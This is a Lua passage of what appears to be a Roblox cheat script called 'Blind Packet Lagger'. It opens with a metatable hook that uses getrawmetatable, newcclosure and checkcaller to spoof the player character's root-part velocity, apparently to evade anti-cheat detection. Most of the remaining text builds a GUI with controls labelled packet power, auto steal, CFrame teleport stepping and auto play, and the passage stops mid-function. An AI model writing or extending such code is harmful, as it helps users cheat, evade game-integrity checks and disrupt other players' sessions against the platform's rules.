local Players      = game:GetService("Players")
local UIS          = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local RS           = game:GetService("ReplicatedStorage")
local HttpService  = game:GetService("HttpService")
local SoundService = game:GetService("SoundService")
local RunService   = game:GetService("RunService")
local ContentProvider = game:GetService("ContentProvider")

local LP            = Players.LocalPlayer
local CONFIG_FILE   = "BPL_Config.json"
local CFG_VER       = 21

do
    local mt = getrawmetatable(game)
    local oldIdx, oldNewIdx
    local spoofedVelocity = Vector3.zero
    if mt then
        oldIdx = mt.__index
        oldNewIdx = mt.__newindex
        setreadonly(mt, false)
        mt.__index = newcclosure(function(self, key)
            if not checkcaller()
                and (key == "AssemblyLinearVelocity" or key == "Velocity")
                and typeof(self) == "Instance"
                and self:IsA("BasePart")
                and self.Name == "HumanoidRootPart"
                and self:IsDescendantOf(LP.Character)
            then
                return spoofedVelocity
            end
            return oldIdx(self, key)
        end)
        mt.__newindex = newcclosure(function(self, key, value)
            if not checkcaller()
                and (key == "AssemblyLinearVelocity" or key == "Velocity")
                and typeof(self) == "Instance"
                and self:IsA("BasePart")
                and self.Name == "HumanoidRootPart"
                and self:IsDescendantOf(LP.Character)
            then
                spoofedVelocity = value
                return
            end
            return oldNewIdx(self, key, value)
        end)
        setreadonly(mt, true)
    end
end

local C = {
    bg       = Color3.fromRGB( 12,  7, 18),
    panel    = Color3.fromRGB( 22, 13, 34),
    input    = Color3.fromRGB( 34, 21, 52),
    hover    = Color3.fromRGB( 55, 36, 80),
    purple   = Color3.fromRGB(140, 60,210),
    pLight   = Color3.fromRGB(200,130,255),
    pDeep    = Color3.fromRGB( 65, 18,120),
    pStroke  = Color3.fromRGB(110, 50,175),
    white    = Color3.fromRGB(245,235,255),
    dim      = Color3.fromRGB(155,130,185),
    glow     = Color3.fromRGB(210,160,255),
    green    = Color3.fromRGB( 80,240,110),
    greenDim = Color3.fromRGB(160,240,175),
}

local BG_MAP = {
    ["Blue"]  ="rbxassetid://128157460234910",
    ["Red"]   ="rbxassetid://95271470866882",
    ["Blind"] ="rbxassetid://116223373187390",
    ["BG1"]   ="rbxassetid://105685344557651",
    ["BG2"]   ="rbxassetid://79064048540290",
    ["BG3"]   ="rbxassetid://102187140836924",
    ["BG4"]   ="rbxassetid://106748294260076",
    ["BG5"]   ="rbxassetid://108043933661579",
    ["BG6"]   ="rbxassetid://90449732588352",
    ["Theme1"]="rbxassetid://113192390134090",
    ["Theme2"]="rbxassetid://95530526683722",
}
local BG_KEYS={}
for k in pairs(BG_MAP) do BG_KEYS[#BG_KEYS+1]=k end
table.sort(BG_KEYS)

local sfxF=Instance.new("Folder"); sfxF.Name="BPL_SFX"; sfxF.Parent=SoundService
local function mkSfx(n,id,v,p)
    local s=Instance.new("Sound"); s.Name=n
    s.SoundId="rbxassetid://"..id; s.Volume=v; s.PlaybackSpeed=p; s.Parent=sfxF; return s
end
local SFX={
    Click  =mkSfx("Click",  9114282417,.35,1.0),
    Hover  =mkSfx("Hover",  9114294822,.15,1.4),
    Start  =mkSfx("Start",  9114300981,.55,0.9),
    Stop   =mkSfx("Stop",   9114303932,.45,.75),
    Toggle =mkSfx("Toggle", 9114307441,.40,1.2),
    Key    =mkSfx("Key",    9114310303,.40,1.6),
    Saved  =mkSfx("Saved",  9114313755,.40,1.3),
    Err    =mkSfx("Err",    9114316718,.40,0.6),
}
local function sfx(n) local s=SFX[n]; if s then s:Stop(); s:Play() end end

local function tw(obj,props,t,sty,dir)
    TweenService:Create(obj, TweenInfo.new(t or .15, sty or Enum.EasingStyle.Quad, dir or Enum.EasingDirection.Out), props):Play()
end
local function corner(obj,r)
    local c=Instance.new("UICorner",obj); c.CornerRadius=UDim.new(0,r or 8); return c
end
local function stroke(obj,col,th,tr)
    local s=Instance.new("UIStroke",obj)
    s.Color=col; s.Thickness=th or 1.5
    s.Transparency=tr or 0
    s.ApplyStrokeMode=Enum.ApplyStrokeMode.Border
    return s
end
local function grad(obj,rot,...)
    local g=Instance.new("UIGradient",obj)
    g.Rotation=rot
    local kp={} for i=1,select("#",...),2 do
        kp[#kp+1]=ColorSequenceKeypoint.new(select(i,...),select(i+1,...))
    end; g.Color=ColorSequence.new(kp); return g
end

local parentGui=(gethui and gethui()) or LP:WaitForChild("PlayerGui")
do local o=parentGui:FindFirstChild("BlindPacketLagger") if o then o:Destroy() end end

local gui=Instance.new("ScreenGui")
gui.Name="BlindPacketLagger"; gui.ResetOnSpawn=false
gui.IgnoreGuiInset=true; gui.ZIndexBehavior=Enum.ZIndexBehavior.Sibling
gui.DisplayOrder=999; gui.Parent=parentGui

local FW,FH,MH = 340, 225, 120

local Main=Instance.new("Frame",gui)
Main.Size=UDim2.new(0,FW,0,FH)
Main.Position=UDim2.fromOffset(20,100)
Main.BackgroundColor3=C.bg
Main.BorderSizePixel=0
Main.ClipsDescendants=true
Main.Active=true
corner(Main,14)

local FadeGroup=Instance.new("CanvasGroup",Main)
FadeGroup.Size=UDim2.new(1,0,1,0)
FadeGroup.BackgroundTransparency=1
FadeGroup.GroupTransparency=1

local BgImg=Instance.new("ImageLabel",FadeGroup)
BgImg.Size=UDim2.new(1,0,1,0); BgImg.BackgroundTransparency=1
BgImg.ZIndex=1; BgImg.ImageTransparency=1; BgImg.ScaleType=Enum.ScaleType.Crop
corner(BgImg,14)

local uiScale=1
local scaleObj=Instance.new("UIScale",Main); scaleObj.Scale=1

local mStroke=stroke(Main,C.pLight,2,0)
local mStrokeGrad=grad(mStroke,0, 0,C.pDeep, 0.5,C.pLight, 1,C.pDeep)
task.spawn(function()
    while mStroke.Parent do
        mStrokeGrad.Rotation=(mStrokeGrad.Rotation+2)%360
        task.wait(.03)
    end
end)

grad(Main,130, 0,Color3.fromRGB(18,10,28), 1,Color3.fromRGB(6,4,12))

local Pts=Instance.new("Frame",FadeGroup)
Pts.Size=UDim2.new(1,0,1,0); Pts.BackgroundTransparency=1; Pts.ZIndex=0
Pts.ClipsDescendants=true; Pts.Active=false
local function spawnPt()
    local d=Instance.new("Frame",Pts)
    local sz=math.random(1,3)
    d.Size=UDim2.new(0,sz,0,sz)
    d.BackgroundColor3=(math.random(2)==1) and C.pLight or C.white
    d.BackgroundTransparency=math.random(55,88)/100
    d.BorderSizePixel=0; d.ZIndex=0; d.Active=false
    local sx=math.random()*.9+.05; local drift=math.random(-18,18)/100
    d.Position=UDim2.new(sx,0,-0.05,0)
    local fall=TweenService:Create(d,TweenInfo.new(math.random(6,12),Enum.EasingStyle.Linear), {Position=UDim2.new(sx+drift,0,1.05,0),BackgroundTransparency=1})
    fall:Play(); fall.Completed:Connect(function() d:Destroy() end)
end
task.spawn(function() while Pts.Parent do spawnPt(); task.wait(math.random(9,20)/100) end end)

local TopBar=Instance.new("Frame",FadeGroup)
TopBar.Size=UDim2.new(1,0,0,52); TopBar.BackgroundColor3=C.panel
TopBar.BackgroundTransparency=0.1; TopBar.BorderSizePixel=0; TopBar.ZIndex=2; TopBar.Active=true
corner(TopBar,14)

local TBF=Instance.new("Frame",TopBar)
TBF.Size=UDim2.new(1,0,0,12); TBF.Position=UDim2.new(0,0,1,-12)
TBF.BackgroundColor3=C.panel; TBF.BackgroundTransparency=0.1; TBF.BorderSizePixel=0; TBF.ZIndex=2

local Stripe=Instance.new("Frame",TopBar)
Stripe.Size=UDim2.new(1,0,0,2); Stripe.Position=UDim2.new(0,0,1,-2)
Stripe.BackgroundColor3=C.purple; Stripe.BorderSizePixel=0; Stripe.ZIndex=3; Stripe.Active=false
grad(Stripe,0, 0,C.pDeep, 0.5,C.pLight, 1,C.pDeep)

local Title=Instance.new("TextLabel",TopBar)
Title.BackgroundTransparency=1; Title.Position=UDim2.new(0,14,0,0)
Title.Size=UDim2.new(1,-120,1,0); Title.Text="BLIND PACKET LAGGER"
Title.Font=Enum.Font.GothamBlack; Title.TextSize=14
Title.TextXAlignment=Enum.TextXAlignment.Left; Title.TextYAlignment=Enum.TextYAlignment.Center
Title.TextColor3=C.white; Title.ZIndex=3; Title.Active=false
local tg=grad(Title,0, 0,C.white, 0.5,C.pLight, 1,C.white)
task.spawn(function()
    local t=0
    while tg.Parent do t=t+.03; tg.Offset=Vector2.new(math.sin(t)*.3,0); task.wait(.03) end
end)

local function mkTopBtn(txt,xoff)
    local b=Instance.new("TextButton",TopBar)
    b.Size=UDim2.new(0,26,0,26); b.Position=UDim2.new(1,xoff,0.5,-13)
    b.BackgroundColor3=C.input; b.BorderSizePixel=0; b.Text=txt
    b.Font=Enum.Font.GothamBlack; b.TextSize=15; b.TextColor3=C.white
    b.AutoButtonColor=false; b.ZIndex=4; b.Active=true; corner(b,8); return b
end
local CollapseBtn=mkTopBtn("−",-30)
local SettingsBtn=mkTopBtn("⚙",-63); SettingsBtn.TextColor3=C.glow; SettingsBtn.TextSize=14

local Body=Instance.new("Frame",FadeGroup)
Body.Position=UDim2.new(0,0,0,52); Body.Size=UDim2.new(1,0,1,-52)
Body.BackgroundTransparency=1; Body.ZIndex=2; Body.Active=true
local Pad=Instance.new("UIPadding",Body)
Pad.PaddingTop=UDim.new(0,11); Pad.PaddingBottom=UDim.new(0,12)
Pad.PaddingLeft=UDim.new(0,14); Pad.PaddingRight=UDim.new(0,14)
local BLayout=Instance.new("UIListLayout",Body)
BLayout.SortOrder=Enum.SortOrder.LayoutOrder; BLayout.Padding=UDim.new(0,7)
BLayout.HorizontalAlignment=Enum.HorizontalAlignment.Center

local function bodyLabel(txt,order)
    local l=Instance.new("TextLabel",Body)
    l.BackgroundTransparency=1; l.Size=UDim2.new(1,0,0,13); l.Text=txt
    l.Font=Enum.Font.GothamBold; l.TextSize=10; l.TextXAlignment=Enum.TextXAlignment.Left
    l.TextColor3=C.dim; l.ZIndex=3; l.LayoutOrder=order; l.Active=false; return l
end

local PowerLabel = bodyLabel("PACKET POWER",1)

local IntRow=Instance.new("Frame",Body)
IntRow.Size=UDim2.new(1,0,0,36); IntRow.BackgroundTransparency=1; IntRow.ZIndex=3
IntRow.LayoutOrder=2; IntRow.Active=false

local function mkArrBtn(txt,x,sz)
    local b=Instance.new("TextButton",IntRow)
    b.Size=UDim2.new(0,sz or 42,1,0); b.Position=UDim2.new(0,x,0,0)
    b.BackgroundColor3=C.input; b.BorderSizePixel=0; b.Text=txt
    b.Font=Enum.Font.GothamBlack; b.TextSize=20; b.TextColor3=C.white
    b.AutoButtonColor=false; b.ZIndex=4; b.Active=true; corner(b,7); return b
end
local Minus=mkArrBtn("−",0, 36)
local Plus =mkArrBtn("+",FW-28-36, 36)

local IntBox=Instance.new("TextBox",IntRow)
IntBox.Position=UDim2.new(0,44,0,0); IntBox.Size=UDim2.new(1,-88,1,0)
IntBox.BackgroundColor3=C.input; IntBox.BorderSizePixel=0; IntBox.Text="42000"
IntBox.PlaceholderText="power"; IntBox.Font=Enum.Font.GothamBlack; IntBox.TextSize=16
IntBox.TextColor3=C.glow; IntBox.PlaceholderColor3=C.dim
IntBox.ClearTextOnFocus=false; IntBox.ZIndex=4; IntBox.Active=true; corner(IntBox,7)

local StartBtn=Instance.new("TextButton",Body)
StartBtn.Size=UDim2.new(1,0,0,44); StartBtn.BackgroundColor3=C.pDeep
StartBtn.BackgroundTransparency=0.25; StartBtn.BorderSizePixel=0; StartBtn.Text="ACTIVATE"
StartBtn.Font=Enum.Font.GothamBlack; StartBtn.TextSize=17; StartBtn.TextColor3=C.pLight
StartBtn.AutoButtonColor=false; StartBtn.ZIndex=4; StartBtn.Active=true; StartBtn.LayoutOrder=3
corner(StartBtn,10)
stroke(StartBtn,C.pLight,1.2,0.35)

local AutoPlayBtn=Instance.new("TextButton",Body)
AutoPlayBtn.Size=UDim2.new(1,0,0,34); AutoPlayBtn.BackgroundColor3=C.pDeep
AutoPlayBtn.BackgroundTransparency=0.25; AutoPlayBtn.BorderSizePixel=0; AutoPlayBtn.Text="AUTO PLAY"
AutoPlayBtn.Font=Enum.Font.GothamBlack; AutoPlayBtn.TextSize=14; AutoPlayBtn.TextColor3=C.glow
AutoPlayBtn.AutoButtonColor=false; AutoPlayBtn.ZIndex=4; AutoPlayBtn.Active=true; AutoPlayBtn.LayoutOrder=4
corner(AutoPlayBtn,8)
stroke(AutoPlayBtn,C.pStroke,1.2,0.35)

local SF_W, SF_H = 400, 340

local SfPanel = Instance.new("Frame", gui)
SfPanel.Size = UDim2.fromOffset(SF_W, SF_H)
SfPanel.Position = UDim2.fromOffset(400, 100)
SfPanel.BackgroundColor3 = C.bg
SfPanel.BorderSizePixel = 0
SfPanel.BackgroundTransparency = 0.25
SfPanel.ZIndex = 10
SfPanel.ClipsDescendants = true
SfPanel.Active = true
SfPanel.Visible = false
corner(SfPanel, 14)
stroke(SfPanel, C.pLight, 2, 0)
local sfPanelGrad = grad(SfPanel, 130, 0, Color3.fromRGB(18,10,28), 1, Color3.fromRGB(6,4,12))
sfPanelGrad.Transparency = NumberSequence.new(0.25)

local SfFadeGroup = Instance.new("CanvasGroup", SfPanel)
SfFadeGroup.Size = UDim2.new(1,0,1,0)
SfFadeGroup.BackgroundTransparency = 1
SfFadeGroup.GroupTransparency = 1

local sfScaleObj = Instance.new("UIScale", SfPanel)
sfScaleObj.Scale = 1

local SfTop=Instance.new("Frame",SfFadeGroup)
SfTop.Size=UDim2.new(1,0,0,52); SfTop.BackgroundColor3=C.panel
SfTop.BackgroundTransparency=0.25; SfTop.BorderSizePixel=0; SfTop.ZIndex=11; SfTop.Active=true
corner(SfTop,14)

local SfTopF=Instance.new("Frame",SfTop)
SfTopF.Size=UDim2.new(1,0,0,12); SfTopF.Position=UDim2.new(0,0,1,-12)
SfTopF.BackgroundColor3=C.panel; SfTopF.BackgroundTransparency=0.1; SfTopF.BorderSizePixel=0; SfTopF.ZIndex=11

local SfStripeSep=Instance.new("Frame",SfTop)
SfStripeSep.Size=UDim2.new(1,0,0,2); SfStripeSep.Position=UDim2.new(0,0,1,-2)
SfStripeSep.BackgroundColor3=C.purple; SfStripeSep.BorderSizePixel=0; SfStripeSep.ZIndex=12; SfStripeSep.Active=false
grad(SfStripeSep,0, 0,C.pDeep, 0.5,C.pLight, 1,C.pDeep)

local SfTitle=Instance.new("TextLabel",SfTop)
SfTitle.BackgroundTransparency=1; SfTitle.Position=UDim2.new(0,14,0,0)
SfTitle.Size=UDim2.new(1,-50,1,0); SfTitle.Text="SETTINGS"
SfTitle.Font=Enum.Font.GothamBlack; SfTitle.TextSize=15
SfTitle.TextXAlignment=Enum.TextXAlignment.Left; SfTitle.TextYAlignment=Enum.TextYAlignment.Center
SfTitle.TextColor3=C.glow; SfTitle.ZIndex=12; SfTitle.Active=false

local SfBackBtn=Instance.new("TextButton",SfTop)
SfBackBtn.Size=UDim2.new(0,26,0,26); SfBackBtn.Position=UDim2.new(1,-34,0.5,-13)
SfBackBtn.BackgroundColor3=C.input; SfBackBtn.BorderSizePixel=0; SfBackBtn.Text="←"
SfBackBtn.Font=Enum.Font.GothamBlack; SfBackBtn.TextSize=16; SfBackBtn.TextColor3=C.white
SfBackBtn.AutoButtonColor=false; SfBackBtn.ZIndex=12; SfBackBtn.Active=true; corner(SfBackBtn,8)

local SfBody=Instance.new("ScrollingFrame",SfFadeGroup)
SfBody.Position=UDim2.new(0,0,0,52); SfBody.Size=UDim2.new(1,0,1,-52)
SfBody.BackgroundTransparency=1; SfBody.BorderSizePixel=0
SfBody.ScrollBarThickness=3; SfBody.ScrollBarImageColor3=C.pStroke
SfBody.CanvasSize=UDim2.new(0,0,0,520); SfBody.ZIndex=11; SfBody.Active=true

local SfPad=Instance.new("UIPadding",SfBody)
SfPad.PaddingLeft=UDim.new(0,14); SfPad.PaddingRight=UDim.new(0,14)
SfPad.PaddingTop=UDim.new(0,12); SfPad.PaddingBottom=UDim.new(0,12)

local SfLayout=Instance.new("UIListLayout",SfBody)
SfLayout.SortOrder=Enum.SortOrder.LayoutOrder; SfLayout.Padding=UDim.new(0,6)
SfLayout.HorizontalAlignment=Enum.HorizontalAlignment.Center

SfLayout:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(function()
    SfBody.CanvasSize=UDim2.new(0,0,0,SfLayout.AbsoluteContentSize.Y+26)
end)

local function sfLabel(txt,order)
    local l=Instance.new("TextLabel",SfBody)
    l.BackgroundTransparency=1; l.Size=UDim2.new(1,0,0,13); l.Text=txt
    l.Font=Enum.Font.GothamBold; l.TextSize=10; l.TextXAlignment=Enum.TextXAlignment.Left
    l.TextColor3=C.dim; l.ZIndex=12; l.LayoutOrder=order; return l
end

local function sfDivider(order)
    local d=Instance.new("Frame",SfBody)
    d.Size=UDim2.new(1,0,0,1); d.BackgroundColor3=C.pStroke
    d.BackgroundTransparency=0.5; d.BorderSizePixel=0; d.ZIndex=12; d.LayoutOrder=order
end

local function sfRow(order, h)
    local r = Instance.new("Frame", SfBody)
    r.Size = UDim2.new(1,0,0,h or 33)
    r.BackgroundTransparency = 1
    r.ZIndex = 12
    r.LayoutOrder = order
    return r
end

local function sfHalf(parent, isLeft)
    local f = Instance.new("Frame", parent)
    f.Size = UDim2.new(0.5, -3, 1, 0)
    f.Position = UDim2.new(isLeft and 0 or 0.5, isLeft and 0 or 3, 0, 0)
    f.BackgroundTransparency = 1
    f.ZIndex = 12
    return f
end

local function sfSmBtn(parent, txt, isLeft)
    local b=Instance.new("TextButton",parent)
    b.Size=UDim2.new(0,36,1,0)
    b.AnchorPoint=Vector2.new(isLeft and 0 or 1, 0)
    b.Position=UDim2.new(isLeft and 0 or 1, 0, 0, 0)
    b.BackgroundColor3=C.input; b.BorderSizePixel=0; b.Text=txt
    b.Font=Enum.Font.GothamBlack; b.TextSize=18; b.TextColor3=C.white
    b.AutoButtonColor=false; b.ZIndex=13; b.Active=true; corner(b,8); return b
end

local function sfValLabel(parent)
    local l=Instance.new("TextLabel",parent)
    l.Position=UDim2.new(0,40,0,0); l.Size=UDim2.new(1,-80,1,0)
    l.BackgroundColor3=C.input; l.BorderSizePixel=0; l.Text="1.0x"
    l.Font=Enum.Font.GothamBlack; l.TextSize=14; l.TextColor3=C.glow
    l.ZIndex=13; corner(l,8); return l
end

local function sfFieldBox(parent, isLeft, defaultText, ph)
    local b=Instance.new("TextBox",parent)
    b.Size=UDim2.new(0.5,-3,1,0)
    b.Position=UDim2.new(isLeft and 0 or 0.5, isLeft and 0 or 3, 0, 0)
    b.BackgroundColor3=C.pDeep; b.BackgroundTransparency=0.25; b.BorderSizePixel=0
    b.Text=defaultText; b.PlaceholderText=ph or ""
    b.Font=Enum.Font.GothamBlack; b.TextSize=14
    b.TextColor3=C.white; b.PlaceholderColor3=C.dim
    b.ClearTextOnFocus=false; b.ZIndex=13; b.Active=true
    corner(b,8); stroke(b, C.pStroke, 1, 0.4)
    return b
end

local function sfHalfBtn(parent, isLeft, txt)
    local b=Instance.new("TextButton",parent)
    b.Size=UDim2.new(0.5,-3,1,0)
    b.Position=UDim2.new(isLeft and 0 or 0.5, isLeft and 0 or 3, 0, 0)
    b.BackgroundColor3=C.pDeep; b.BackgroundTransparency=0.25; b.BorderSizePixel=0
    b.Text=txt; b.Font=Enum.Font.GothamBlack; b.TextSize=12; b.TextColor3=C.dim
    b.AutoButtonColor=false; b.ZIndex=13; b.Active=true
    corner(b,8); stroke(b, C.pStroke, 1.2, 0.35)
    return b
end

sfLabel("TOGGLE KEYBIND   ·   HIDE POWER", 1)
local TopRow = sfRow(2, 33)

local KeyBtn = Instance.new("TextButton", TopRow)
KeyBtn.Size = UDim2.new(0.5, -3, 1, 0)
KeyBtn.Position = UDim2.new(0, 0, 0, 0)
KeyBtn.BackgroundColor3 = C.input; KeyBtn.BorderSizePixel = 0
KeyBtn.Text = "V"; KeyBtn.Font = Enum.Font.GothamBlack; KeyBtn.TextSize = 14; KeyBtn.TextColor3 = C.glow
KeyBtn.AutoButtonColor = false; KeyBtn.ZIndex = 13; KeyBtn.Active = true
corner(KeyBtn, 8)

local HidePowerBtn = Instance.new("TextButton", TopRow)
HidePowerBtn.Size = UDim2.new(0.5, -3, 1, 0)
HidePowerBtn.Position = UDim2.new(0.5, 3, 0, 0)
HidePowerBtn.BackgroundColor3 = C.pDeep
HidePowerBtn.BackgroundTransparency = 0.25
HidePowerBtn.BorderSizePixel = 0
HidePowerBtn.Text = "HIDE: OFF"
HidePowerBtn.Font = Enum.Font.GothamBlack
HidePowerBtn.TextSize = 12
HidePowerBtn.TextColor3 = C.dim
HidePowerBtn.AutoButtonColor = false
HidePowerBtn.ZIndex = 13
HidePowerBtn.Active = true
corner(HidePowerBtn, 8)
stroke(HidePowerBtn, C.pStroke, 1.2, 0.35)

local listeningKey = false

sfLabel("AUTO STEAL   ·   RADIUS", 3)
local StealRow = sfRow(4, 33)

local AutoStealBtn = Instance.new("TextButton", StealRow)
AutoStealBtn.Size = UDim2.new(0.5, -3, 1, 0)
AutoStealBtn.Position = UDim2.new(0, 0, 0, 0)
AutoStealBtn.BackgroundColor3 = C.pDeep; AutoStealBtn.BackgroundTransparency = 0.25
AutoStealBtn.BorderSizePixel = 0; AutoStealBtn.Text = "OFF"
AutoStealBtn.Font = Enum.Font.GothamBlack; AutoStealBtn.TextSize = 12; AutoStealBtn.TextColor3 = C.dim
AutoStealBtn.AutoButtonColor = false; AutoStealBtn.ZIndex = 13; AutoStealBtn.Active = true
corner(AutoStealBtn, 8)
stroke(AutoStealBtn, C.pStroke, 1.2, 0.35)

local RadiusBox = sfFieldBox(StealRow, false, "48", "radius")

local autoStealOn = false
local BlindHub    = nil

local function setAutoStealUI(on)
    if on then
        AutoStealBtn.Text = "◉  ON"
        tw(AutoStealBtn, {BackgroundColor3 = Color3.fromRGB(18,55,22), BackgroundTransparency = 0.08, TextColor3 = C.green}, 0.2)
    else
        AutoStealBtn.Text = "OFF"
        tw(AutoStealBtn, {BackgroundColor3 = C.pDeep, BackgroundTransparency = 0.25, TextColor3 = C.dim}, 0.2)
    end
end

local saveConfig

AutoStealBtn.MouseButton1Click:Connect(function()
    sfx("Click")
    if not BlindHub then sfx("Err"); return end
    autoStealOn = not autoStealOn
    if autoStealOn then BlindHub.enable() else BlindHub.disable() end
    setAutoStealUI(autoStealOn)
    sfx(autoStealOn and "Start" or "Stop")
    if saveConfig then saveConfig() end
end)
AutoStealBtn.MouseEnter:Connect(function()
    if not autoStealOn then tw(AutoStealBtn, {BackgroundColor3 = C.hover}, .1) end
    sfx("Hover")
end)
AutoStealBtn.MouseLeave:Connect(function()
    if not autoStealOn then tw(AutoStealBtn, {BackgroundColor3 = C.pDeep}, .1) end
end)

sfLabel("UI SCALE   ·   AUTO GRAB SCALE", 5)
local ScaleRow = sfRow(6, 36)

local LeftScaleGroup = sfHalf(ScaleRow, true)
local ScaleMinus = sfSmBtn(LeftScaleGroup, "−", true)
local ScalePlus  = sfSmBtn(LeftScaleGroup, "+", false)
local ScaleVal   = sfValLabel(LeftScaleGroup)

local RightScaleGroup = sfHalf(ScaleRow, false)
local GrabScaleMinus = sfSmBtn(RightScaleGroup, "−", true)
local GrabScalePlus  = sfSmBtn(RightScaleGroup, "+", false)
local GrabScaleVal   = sfValLabel(RightScaleGroup)

sfLabel("PACKET MODE", 7)
local ModeRow = sfRow(8, 36)

local NormalModeBtn = Instance.new("TextButton", ModeRow)
NormalModeBtn.Size = UDim2.new(0.5, -3, 1, 0)
NormalModeBtn.Position = UDim2.new(0, 0, 0, 0)
NormalModeBtn.BackgroundColor3 = C.pDeep
NormalModeBtn.BackgroundTransparency = 0.25
NormalModeBtn.BorderSizePixel = 0
NormalModeBtn.Text = "NORMAL"
NormalModeBtn.Font = Enum.Font.GothamBlack
NormalModeBtn.TextSize = 12
NormalModeBtn.TextColor3 = C.pLight
NormalModeBtn.AutoButtonColor = false
NormalModeBtn.ZIndex = 13
NormalModeBtn.Active = true
corner(NormalModeBtn, 8)
stroke(NormalModeBtn, C.pLight, 1.2, 0.35)

local CFrameModeBtn = Instance.new("TextButton", ModeRow)
CFrameModeBtn.Size = UDim2.new(0.5, -3, 1, 0)
CFrameModeBtn.Position = UDim2.new(0.5, 3, 0, 0)
CFrameModeBtn.BackgroundColor3 = C.input
CFrameModeBtn.BorderSizePixel = 0
CFrameModeBtn.Text = "CFRAME"
CFrameModeBtn.Font = Enum.Font.GothamBlack
CFrameModeBtn.TextSize = 12
CFrameModeBtn.TextColor3 = C.dim
CFrameModeBtn.AutoButtonColor = false
CFrameModeBtn.ZIndex = 13
CFrameModeBtn.Active = true
corner(CFrameModeBtn, 8)
stroke(CFrameModeBtn, C.pStroke, 1.2, 0.35)

sfLabel("CFRAME STUDS   ·   CFRAME DELAY", 9)
local CFRow = sfRow(10, 36)
local StudsBox    = sfFieldBox(CFRow, true,  "15",   "studs")
local IntervalBox = sfFieldBox(CFRow, false, "0.06", "delay")

sfLabel("AUTO PLAY KEY   ·   AUTO PLAY SPEED", 11)
local AutoPlayRow = sfRow(12, 33)

local AutoPlayKeyBtn = Instance.new("TextButton", AutoPlayRow)
AutoPlayKeyBtn.Size = UDim2.new(0.5, -3, 1, 0)
AutoPlayKeyBtn.Position = UDim2.new(0, 0, 0, 0)
AutoPlayKeyBtn.BackgroundColor3 = C.input
AutoPlayKeyBtn.BorderSizePixel = 0
AutoPlayKeyBtn.Text = "F"
AutoPlayKeyBtn.Font = Enum.Font.GothamBlack
AutoPlayKeyBtn.TextSize = 14
AutoPlayKeyBtn.TextColor3 = C.glow
AutoPlayKeyBtn.AutoButtonColor = false
AutoPlayKeyBtn.ZIndex = 13
AutoPlayKeyBtn.Active = true
corner(AutoPlayKeyBtn, 8)

local AutoPlaySpeedBox = sfFieldBox(AutoPlayRow, false, "60", "speed")

sfLabel("AUTO SWITCH ON STEALS", 13)
local AutoSwitchRow = sfRow(14, 33)
local AutoNormalBtn = sfHalfBtn(AutoSwitchRow, true, "AUTO NORMAL")
local AutoCFrameBtn = sfHalfBtn(AutoSwitchRow, false, "AUTO CFRAME")

sfDivider(15)
sfLabel("BACKGROUND IMAGE", 16)

local BgGrid=Instance.new("Frame",SfBody)
BgGrid.BackgroundTransparency=1; BgGrid.ZIndex=12; BgGrid.LayoutOrder=17

local BgGridLayout=Instance.new("UIGridLayout",BgGrid)
BgGridLayout.CellSize=UDim2.new(0,46,0,46); BgGridLayout.CellPadding=UDim2.new(0,6,0,6)
BgGridLayout.SortOrder=Enum.SortOrder.LayoutOrder
BgGridLayout:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(function()
    BgGrid.Size=UDim2.new(1,0,0,BgGridLayout.AbsoluteContentSize.Y+2)
end)

sfDivider(18)
local ResetBtn=Instance.new("TextButton",SfBody)
ResetBtn.Size=UDim2.new(1,0,0,30); ResetBtn.BackgroundColor3=C.input; ResetBtn.BorderSizePixel=0
ResetBtn.Text="RESET TO DEFAULT"; ResetBtn.Font=Enum.Font.GothamBlack; ResetBtn.TextSize=12
ResetBtn.TextColor3=C.white; ResetBtn.AutoButtonColor=false; ResetBtn.ZIndex=13
ResetBtn.Active=true; ResetBtn.LayoutOrder=19; corner(ResetBtn,8)

local lagging      = false
local lagThread, pulseThread
local intensity    = 42000
local toggleKey    = Enum.KeyCode.V
local toggleKeyName= "V"
local collapsed    = false
local startTime    = tick()
local curBgKey     = "Blue"
local bgBtnRef     = {}
local settingsOpen = false
local dragMain, dragSf
local stealRadius  = 48
local grabScale    = 1.0
local packetMode   = "Normal"
local cframeStuds  = 15
local cframeInterval = 0.06
local cframeThread
local autoSwitchNormal = false
local autoSwitchCFrame = false
local hidePower    = false
local sfCurrentScale = 1
local autoPlaySpeed = 60
local autoPlayKey = Enum.KeyCode.F
local autoPlayKeyName = "F"
local listeningAutoPlayKey = false
local AP_L1 = Vector3.new(-476.47, -6.28, 92.73)
local AP_L2 = Vector3.new(-483.12, -4.95, 94.81)
local AP_R1 = Vector3.new(-476.16, -6.52, 25.62)
local AP_R2 = Vector3.new(-483.06, -5.03, 25.48)

local AP_L_SIDE    = Vector3.new(-473.18, -7.19, 95.43)
local AP_L_COLLECT = Vector3.new(-471.70, -7.13, 15.84)

local AP_R_SIDE    = Vector3.new(-473.01, -7.19, 26.44)
local AP_R_COLLECT = Vector3.new(-472.16, -6.90, 106.73)
local autoLeftOn = false
local autoRightOn = false
local leftConn, rightConn
local carryAnimConn
local CARRY_ANIM_ID = "71186871415348"

local function clampInt(v)
    v=tonumber(v); if not v then return intensity end
    return math.clamp(math.floor(v),1,100000)
end
local function refreshIntDisplay()
    if hidePower then
        IntBox.Text = string.rep("•", math.max(4, #tostring(intensity)))
    else
        IntBox.Text = tostring(intensity)
    end
end
local function updateInt()
    if not hidePower then
        intensity = clampInt(IntBox.Text)
    end
    refreshIntDisplay()
end
local function setInt(v)
    intensity = clampInt(v)
    refreshIntDisplay()
    sfx("Click")
end
local function applyHidePowerUI(silent)
    if hidePower then
        HidePowerBtn.Text = "◉ HIDE: ON"
        if silent then
            HidePowerBtn.BackgroundColor3 = Color3.fromRGB(18,55,22)
            HidePowerBtn.BackgroundTransparency = 0.08
            HidePowerBtn.TextColor3 = C.green
        else
            tw(HidePowerBtn, {BackgroundColor3 = Color3.fromRGB(18,55,22), BackgroundTransparency = 0.08, TextColor3 = C.green}, 0.2)
        end
    else
        HidePowerBtn.Text = "HIDE: OFF"
        if silent then
            HidePowerBtn.BackgroundColor3 = C.pDeep
            HidePowerBtn.BackgroundTransparency = 0.25
            HidePowerBtn.TextColor3 = C.dim
        else
            tw(HidePowerBtn, {BackgroundColor3 = C.pDeep, BackgroundTransparency = 0.25, TextColor3 = C.dim}, 0.2)
        end
    end
    IntBox.TextEditable = not hidePower
    IntBox.TextColor3 = hidePower and C.dim or C.glow
    refreshIntDisplay()
end

local function nameToKey(n)
    local ok,k=pcall(function() return Enum.KeyCode[n] end)
